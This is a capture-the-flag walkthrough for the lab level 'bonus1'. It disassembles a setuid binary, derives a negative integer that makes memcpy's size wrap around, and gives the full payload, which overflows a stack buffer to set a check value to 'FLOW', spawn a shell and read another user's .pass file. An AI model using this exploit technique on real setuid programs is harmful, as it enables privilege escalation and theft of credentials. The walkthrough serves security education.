# Bonus 1


<br>

### >> [Flag file](./flag) <<

<br>

### >> [Source file](./source.c) <<

<br>


## TL;DR:

```bash
echo cat /home/user/bonus2/.pass | ./bonus1 -2147483637 $(echo -e 'AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA\x46\x4c\x4f\x57')
```

<br>


## Explanation:


#### Step 1:

- What's in the home directory:
```bash
ls -la
```

> ```
> total 17
> dr-xr-x---+ 1 bonus1 bonus1   80 Mar  6  2016 .
> dr-x--x--x  1 root   root    340 Sep 23  2015 ..
> -rw-r--r--  1 bonus1 bonus1  220 Apr  3  2012 .bash_logout
> -rw-r--r--  1 bonus1 bonus1 3530 Sep 23  2015 .bashrc
> -rwsr-s---+ 1 bonus2 users  5043 Mar  6  2016 bonus1
> -rw-r--r--+ 1 bonus1 bonus1   65 Sep 23  2015 .pass
> -rw-r--r--  1 bonus1 bonus1  675 Apr  3  2012 .profile
> ```


#### Step 2:

- Let's see what functions are in the `bonus1` binary:
```bash
gdb -q ./bonus1
info function
```

> ```asm
> 0x080482d4  _init
> 0x08048320  memcpy
> 0x08048320  memcpy@plt
> 0x08048330  __gmon_start__
> 0x08048330  __gmon_start__@plt
> 0x08048340  __libc_start_main
> 0x08048340  __libc_start_main@plt
> 0x08048350  execl
> 0x08048350  execl@plt
> 0x08048360  atoi
> 0x08048360  atoi@plt
> 0x08048370  _start
> 0x080483a0  __do_global_dtors_aux
> 0x08048400  frame_dummy
> 0x08048424  main
> 0x080484b0  __libc_csu_init
> 0x08048520  __libc_csu_fini
> 0x08048522  __i686.get_pc_thunk.bx
> 0x08048530  __do_global_ctors_aux
> 0x0804855c  _fini
> ```
> Only the `main` function seems interesting.


#### Step 3:

- Let's disassemble the `main` function:

```bash
disas main
```

> ```asm
> Dump of assembler code for function main:
>     0x08048424 <+0>:     push   %ebp
>     0x08048425 <+1>:     mov    %esp,%ebp
>     0x08048427 <+3>:     and    $0xfffffff0,%esp          ; align stack to 16 bytes
>     0x0804842a <+6>:     sub    $0x40,%esp                ; allocate 64 bytes on stack (0x14..0x3f)
>     0x0804842d <+9>:     mov    0xc(%ebp),%eax            ; %eax = argv (at ebp + 0xc)
>     0x08048430 <+12>:    add    $0x4,%eax                 ; %eax = &argv[1]
>     0x08048433 <+15>:    mov    (%eax),%eax               ; %eax = argv[1]
>     0x08048435 <+17>:    mov    %eax,(%esp)               ; arg1 = argv[1]
>     0x08048438 <+20>:    call   0x8048360 <atoi@plt>      ; %eax = atoi(argv[1]) (signed int)
>     0x0804843d <+25>:    mov    %eax,0x3c(%esp)           ; [esp+0x3c] = n (signed int)
>     0x08048441 <+29>:    cmpl   $0x9,0x3c(%esp)           ; compare n with 9 (0x9)
>     0x08048446 <+34>:    jle    0x804844f <main+43>       ; signed jump if n <= 9 (allows negative n!)
>     0x08048448 <+36>:    mov    $0x1,%eax                 ; return value = 1
>     0x0804844d <+41>:    jmp    0x80484a3 <main+127>      ; return 1
>     0x0804844f <+43>:    mov    0x3c(%esp),%eax           ; %eax = n
>     0x08048453 <+47>:    lea    0x0(,%eax,4),%ecx         ; %ecx = n * 4 (size = 4 * n bytes)
>     0x0804845a <+54>:    mov    0xc(%ebp),%eax            ; %eax = argv
>     0x0804845d <+57>:    add    $0x8,%eax                 ; %eax = &argv[2]
>     0x08048460 <+60>:    mov    (%eax),%eax               ; %eax = argv[2] (src pointer)
>     0x08048462 <+62>:    mov    %eax,%edx                 ; arg2 = argv[2]
>     0x08048464 <+64>:    lea    0x14(%esp),%eax           ; %eax = &buf[0] (at esp + 0x14, 40 bytes to [esp+0x3c])
>     0x08048468 <+68>:    mov    %ecx,0x8(%esp)            ; arg3 = n * 4 (unsigned size_t in memcpy)
>     0x0804846c <+72>:    mov    %edx,0x4(%esp)            ; arg2 = argv[2]
>     0x08048470 <+76>:    mov    %eax,(%esp)               ; arg1 = buf
>     0x08048473 <+79>:    call   0x8048320 <memcpy@plt>    ; memcpy(buf, argv[2], n * 4)
>     0x08048478 <+84>:    cmpl   $0x574f4c46,0x3c(%esp)    ; compare [esp+0x3c] with 0x574f4c46 ("FLOW" in little-endian)
>     0x08048480 <+92>:    jne    0x804849e <main+122>      ; if not equal, return 0
>     0x08048482 <+94>:    movl   $0x0,0x8(%esp)            ; arg3 = (char *)NULL
>     0x0804848a <+102>:   movl   $0x8048580,0x4(%esp)      ; arg2 = "sh" (0x8048580)
>     0x08048492 <+110>:   movl   $0x8048583,(%esp)         ; arg1 = "/bin/sh" (0x8048583)
>     0x08048499 <+117>:   call   0x8048350 <execl@plt>     ; execl("/bin/sh", "sh", NULL)
>     0x0804849e <+122>:   mov    $0x0,%eax                 ; return value = 0
>     0x080484a3 <+127>:   leave  
>     0x080484a4 <+128>:   ret    
> End of assembler dump.
> ```
> See the [source.c](./source.c) to understand better.

- To execute the shell, we need to make `n` equal to `0x574f4c46`.<br>
  But we can't because if `n > 9`, the program returns `1`.

- Because `n` is just after `buf[40]`, we can overflow the buffer to change the value of `n`.<br>
  To do that, we need to copy at least 44 bytes (40 for the buffer + 4 for `n`).<br>
  But since `memcpy` copies `n * 4` bytes, `n` should be at least 11 --> `> 9` so it will not work.

- There is another way to find a value of `n` such as `n * 4 >= 44` -> Do an Int Overflow !


#### Step 4:

Let's find a value of `n` such as `n * 4 >= 44` and `n <= 9`.

$$ n \times 4 \equiv 44 \mod 2^{32} $$
$$ n \times 4 = 44 + k \times 2^{32}, \ \ k \in \mathbb{Z} $$
$$ n = \frac{44 + k \times 2^{32}}{4} = 11 + k \times 2^{30} $$

| $k$ |                $n$ | $\in \left[-2^{32}; \ 2^{32} - 1\right]$ | $\gt 9$ |
| --: | -----------------: | ---------------------------------------: | ------: |
| $0$ |               $11$ |                                     $11$ |  `True` |
| $1$ | $1\ 073\ 741\ 835$ |                       $1\ 073\ 741\ 835$ |  `True` |
| $2$ | $2\ 147\ 483\ 659$ |                      $-2\ 147\ 483\ 637$ | `False` |

So `n` should be `-2147483637` (`0x8000000b`).


#### Step 5:

- The first argument must be `-2147483637`.

- The second must be 40 bytes of junk + 4 bytes of `0x574f4c46` to overwrite `n`.
  ```
  AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA\x46\x4c\x4f\x57
  ```

- All together:
```bash
./bonus1 -2147483637 $(echo -e 'AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA\x46\x4c\x4f\x57')
```


#### Step 6:

- Don't forget to get the flag:
```bash
cat /home/user/bonus2/.pass
```


<br>

[[<<]](/bonus0/walkthrough.md) &nbsp; [[Back to main page]](/Readme.md) &nbsp; [[>>]](/bonus2/walkthrough.md)
